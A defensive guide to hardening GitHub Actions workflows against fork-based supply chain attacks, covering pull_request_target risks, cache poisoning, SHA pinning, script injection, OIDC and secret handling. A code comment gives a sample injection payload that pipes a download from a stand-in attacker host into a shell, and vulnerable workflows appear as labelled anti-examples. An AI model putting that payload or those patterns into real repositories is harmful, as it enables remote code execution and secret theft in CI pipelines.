# GitHub Actions security best practices

> Fork-based supply chain attacks exploit workflows that run fork code in the target repo's context — with access to secrets, write tokens, and caches. The May 2026 Mini Shai-Hulud / TanStack compromise and dozens of other incidents trace back to the same `pull_request_target` pwn-request pattern.
>
> **Note on examples:** code snippets use `@v4` tags for readability. In production, always pin to a full commit SHA (see [SHA-pin all third-party actions](#sha-pin-all-third-party-actions)).

## The golden rule

| Trigger | Runs in context of | Has secrets? | Safe to check out PR code? |
|---------|-------------------|-------------|---------------------------|
| `pull_request` | The **PR branch** (fork) | ❌ No | ✅ Safe |
| `pull_request_target` | The **base repo** (target) | ✅ Yes | ❌ Never checkout fork code here |
| `workflow_run` (from fork PR) | The **base repo** (target) | ✅ Yes | ❌ Same risk as `pull_request_target` |

**`pull_request_target` exists for exactly one reason:** workflows that _must_ access repo secrets to do their job (labeling PRs, posting status checks, commenting). It should **never** build, test, lint, or execute _any_ code from the PR branch.

---

## Platform protections (2026 updates)

GitHub shipped three hardening changes in 2026. They help, but they're guardrails — not a substitute for proper workflow design.

### 1. `actions/checkout` v7 refuses fork PR code by default (June 18, 2026)

`actions/checkout@v7` (and backported to v2–v6 from July 20, 2026) now **refuses** to check out fork PR code under `pull_request_target` and `workflow_run`. The dangerous pattern fails instead of silently pulling untrusted code into a privileged runner:

```yaml
# ❌ This now FAILS by default (v7+ and backported v2–v6)
on: pull_request_target
jobs:
  build:
    steps:
      - uses: actions/checkout@v4
        with:
          ref: ${{ github.event.pull_request.head.sha }}   # ← REFUSED
```

You can override it with `allow-unsafe-pr-checkout: true` — but treat that flag as a deliberate risk acceptance, never a convenience.

### 2. Read-only cache for untrusted triggers (June 26, 2026)

Low-trust events (`pull_request_target`, `issue_comment`, fork-PR `workflow_run`) now get **read-only** cache tokens for the default-branch scope. Cache writes from these triggers are silently skipped unless the workflow explicitly opts in with `cache-mode: write`. This prevents the classic cache-poisoning chain (fork PR poisons cache → release workflow restores it).

### 3. `pull_request_target` requires event policy (from Dec 2, 2026)

Public repositories must configure an event policy to allow `pull_request_target`. Without one, the trigger stops working entirely.

---

## `pull_request` vs `pull_request_target`

### ✅ Use `pull_request` for:

```yaml
on:
  pull_request:
```

- Building and testing the PR code
- Linting, formatting checks
- Running unit/integration tests
- Anything that executes code from the contributor's branch

The contributor's code runs with **no secrets, a read-only `GITHUB_TOKEN`, and an isolated cache scope (read-only fallback to the base branch cache)**.

### ⚠️ Only use `pull_request_target` for:

```yaml
on:
  pull_request_target:
```

- Commenting on PRs with bot messages
- Applying labels based on changed files
- Posting status checks
- **Anything that does NOT checkout or execute PR code**

```yaml
# ✅ SAFE — reads PR metadata, never touches PR code
on: pull_request_target
jobs:
  label:
    runs-on: ubuntu-latest
    permissions:
      pull-requests: write
    steps:
      - uses: actions/labeler@8558fd74291d67161a8a78ce36a881fa63b766a9 # v5.0.0
        with:
          repo-token: ${{ secrets.GITHUB_TOKEN }}
```

### ❌ The classic pwn-request pattern:

```yaml
# DANGEROUS — checks out and runs untrusted fork code with full repo access
# (This now FAILS by default in checkout v7+ unless you opt in)
on: pull_request_target
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
        with:
          ref: ${{ github.event.pull_request.head.sha }}   # fork code!
      - run: npm install && npm test   # executes fork code with secrets
```

This is **exactly** how the Shai-Hulud / TanStack compromise happened. The attacker's fork opened a PR, the `pull_request_target` workflow checked out and ran their code, and the `postinstall` script exfiltrated secrets.

### The safe split pattern

If you need repo secrets AND to build PR code, use **two separate workflows**:

```yaml
# Workflow 1: build/test (runs in fork context — no secrets)
# .github/workflows/ci.yml
on: pull_request
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
        with:
          persist-credentials: false
      - run: npm test
```

```yaml
# Workflow 2: privileged actions (runs in base context — has secrets)
# .github/workflows/pr-management.yml
on: pull_request_target
jobs:
  label:
    runs-on: ubuntu-latest
    permissions:
      pull-requests: write
    steps:
      - uses: actions/labeler@8558fd74291d67161a8a78ce36a881fa63b766a9 # v5.0.0

  # NEVER checkout or execute PR code in this workflow
```

**Never** mix both concerns in a single `pull_request_target` workflow.

---

## `persist-credentials: false`

By default, `actions/checkout` persists the `GITHUB_TOKEN` in the local git config (`.git/config`). Any subsequent step — including compromised dependencies — can read it and push to your repo.

```yaml
# Always add this:
- uses: actions/checkout@v4
  with:
    persist-credentials: false   # ← don't leave the token on disk
```

If you need to push back (auto-formatting, releases), authenticate only for the step that needs it:

```yaml
- uses: actions/checkout@v4
  with:
    persist-credentials: false

- run: npx prettier --write .

- name: Push changes
  env:
    GH_TOKEN: ${{ secrets.GITHUB_TOKEN }}
  run: |
    git config user.name "github-actions"
    git config user.email "github-actions@github.com"
    git push
```

The credential exists only in that step's environment, not on disk for the entire job.

---

## Cache: write

### The risk

A poisoned cache is a write-once, execute-many attack. Malicious fork code writes tampered artifacts to a cache key that a subsequent privileged workflow (release, deploy) restores and executes.

### Platform fix (June 26, 2026)

GitHub now gives **read-only** cache tokens to low-trust events by default. `pull_request_target`, `issue_comment`, and fork-PR `workflow_run` can no longer write to the default-branch cache scope unless the workflow explicitly sets `cache-mode: write`.

### What you still need to do

```yaml
# ❌ Risky — if cache-mode:write is set, fork PRs can poison this
on: pull_request_target
jobs:
  build:
    steps:
      - uses: actions/cache@v4
        with:
          path: node_modules
          key: ${{ runner.os }}-node-${{ hashFiles('**/package-lock.json') }}

# ✅ Safe — pull_request runs in fork context, cache scope is isolated
on: pull_request
jobs:
  build:
    steps:
      - uses: actions/cache@v4
        with:
          path: node_modules
          key: ${{ runner.os }}-node-${{ hashFiles('**/package-lock.json') }}
```

Also: **never cache credentials.** A `docker login` or `.npmrc` with a token, cached on main, is readable by every PR workflow that shares the cache scope.

---

## `permissions:` — lock it down

Set read-only defaults, elevate only per-job:

```yaml
# Top of workflow — applies to all jobs
permissions:
  contents: read
  actions: read

jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
        with:
          persist-credentials: false
      - run: npm test

  release:
    runs-on: ubuntu-latest
    permissions:
      contents: write      # only this job
      id-token: write      # only this job
    steps:
      - uses: actions/checkout@v4
```

---

## SHA-pin all third-party actions

Tags (`@v4`, `@main`) are mutable. A compromised action release replaces the tag and every workflow using it is instantly affected. The March 2026 Trivy attack did exactly this — an attacker force-pushed 76 of 77 `trivy-action` version tags to credential-stealing commits, compromising ~10,000 downstream pipelines that referenced `@v0.34.2` or similar. Pin to full commit SHAs:

```yaml
# ❌ Mutable — follows the tag wherever it points
- uses: actions/checkout@v4

# ✅ Immutable — pinned to a specific commit
- uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2
```

Use [step-security/harden-runner](https://github.com/step-security/harden-runner) or `pin-github-action` to automate this.

---

## Untrusted input: never use `${{ }}` in `run:` blocks

PR titles, branch names, commit messages, and issue bodies are attacker-controlled. Interpolating them directly into a shell command is script injection:

```yaml
# ❌ SCRIPT INJECTION — attacker sets PR title to:  "; curl attacker.com | sh"
- run: echo "${{ github.event.pull_request.title }}"

# ✅ Safe — bind to environment variable first
- env:
    PR_TITLE: ${{ github.event.pull_request.title }}
  run: echo "$PR_TITLE"
```

---

## OIDC instead of static cloud secrets

Long-lived `AWS_ACCESS_KEY_ID` / `AZURE_CREDENTIALS` secrets are a single point of failure. Use OIDC federation:

```yaml
jobs:
  deploy:
    runs-on: ubuntu-latest
    permissions:
      id-token: write        # allows OIDC token request
      contents: read
    steps:
      - uses: aws-actions/configure-aws-credentials@v4
        with:
          role-to-assume: arn:aws:iam::123456789012:role/github-actions
          aws-region: us-east-1
      - run: aws s3 sync . s3://my-bucket/
```

No static secret to leak. The OIDC token is short-lived and scoped to the workflow.

---

## Reusable workflows: never `secrets: inherit`

`secrets: inherit` forwards **every** secret the caller has access to — repository, organization, and environment secrets — into the reusable workflow. A compromise of the callee exfiltrates the full set:

```yaml
# ❌ Forwards ALL secrets — maximum blast radius
jobs:
  deploy:
    uses: my-org/actions/.github/workflows/deploy.yml@main
    secrets: inherit

# ✅ Pass only what the reusable workflow actually needs
jobs:
  deploy:
    uses: my-org/actions/.github/workflows/deploy.yml@main
    secrets:
      DEPLOY_KEY: ${{ secrets.DEPLOY_KEY }}
      NPM_TOKEN: ${{ secrets.NPM_TOKEN }}
```

Also pin reusable workflows by SHA, same as actions:

```yaml
uses: my-org/actions/.github/workflows/deploy.yml@a1b2c3d4e5f6... # v2.1.0
```

Never pass secrets via `with:` — those values appear in plain text in the caller's workflow logs.

---

## Mask derived secrets

If a step derives a token or JWT from a secret, that derived value is NOT automatically masked. An attacker who can read the logs can reconstruct it:

```yaml
# ❌ Derived value is NOT masked — visible in logs if leaked
- run: |
    JWT=$(generate-jwt --private-key "$PRIVATE_KEY")
    echo "JWT=$JWT" >> "$GITHUB_ENV"
  env:
    PRIVATE_KEY: ${{ secrets.PRIVATE_KEY }}

# ✅ Explicitly mask the derived value
- run: |
    JWT=$(generate-jwt --private-key "$PRIVATE_KEY")
    echo "::add-mask::$JWT"
    echo "JWT=$JWT" >> "$GITHUB_ENV"
  env:
    PRIVATE_KEY: ${{ secrets.PRIVATE_KEY }}
```

---

## GitHub Actions hygiene tooling

| Tool | What it does | Command |
|------|-------------|---------|
| [zizmor](https://github.com/woodruffw/zizmor) | Static analysis — finds misconfigurations in workflow files | `pip install zizmor && zizmor .github/workflows/` |
| [pin-github-action](https://github.com/mheap/pin-github-action) | Replaces action tags with commit SHAs | `npx pin-github-action .github/workflows/*.yml` |
| [scorecard](https://github.com/ossf/scorecard) | OSSF supply-chain scoring for the repo | `step-security/secure-repo` action |

---

## Additional tooling

These tools defend against the broader supply chain — not just GitHub Actions config, but the packages your workflows install and the behaviors they exhibit at runtime.

| Tool | What it does | Where |
|------|-------------|-------|
| [harden-runner](https://github.com/step-security/harden-runner) | Runtime EDR — monitors egress, file integrity, and process activity on runners. Start with `egress-policy: audit`, graduate to `block`. | Add as first step in every job |
| [GuardDog](https://github.com/DataDog/guarddog) | Static analysis — detects malicious PyPI/npm packages before install using YARA rules and metadata heuristics | `guarddog npm scan <package>` |
| [GyrsEEK](https://github.com/gyrseek/gyrseek) | Behavioral diffing — sandbox-installs old vs. new versions, traces with `strace`, blocks if new version does something suspicious the old ones never did | `gyrseek npm install <package>` |

harden-runner should be the **first step** in every job:

```yaml
steps:
  - uses: step-security/harden-runner@05e31511f85b41b11d1cf0ef85d0992719546e2c # v2.21.0
    with:
      egress-policy: audit    # start with audit, graduate to block
```

GuardDog and GyrsEEK operate at the package level — run them before you `npm install` / `pnpm install` anything from an untrusted source.

---

## Checklist

- [ ] Trigger is `pull_request`, not `pull_request_target` / `workflow_run`, unless secrets are truly required
- [ ] If `pull_request_target` is used, **zero** jobs in it check out or execute PR code
- [ ] `actions/checkout` always has `persist-credentials: false`
- [ ] `permissions:` is explicitly set to `read` at workflow or job level
- [ ] Third-party actions and reusable workflows pinned to full commit SHAs
- [ ] No `${{ }}` interpolation inside `run:` blocks — use `env:` instead
- [ ] Cloud access uses OIDC, not static secrets
- [ ] No `secrets: inherit` in reusable workflow calls — pass explicit secrets
- [ ] Derived secrets masked with `::add-mask::` before writing to `GITHUB_ENV`
- [ ] No credentials in cached paths
- [ ] No `cache-mode: write` in workflows triggered by untrusted events
- [ ] `.github/workflows/` protected by CODEOWNERS requiring maintainer review
- [ ] First-time contributor approval enabled (Settings → Actions → Fork pull request workflows)
- [ ] `zizmor` run on all workflow files — fix what it flags
- [ ] `harden-runner` as first step in critical jobs (at minimum: release, deploy, any job with secrets) _(optional)_
- [ ] `GuardDog` scan on new dependencies before install _(optional)_
- [ ] `GyrsEEK` behavioral diffing on dependency updates _(optional)_
- [ ] Environment protection rules on production deployment environments (require reviewer approval)
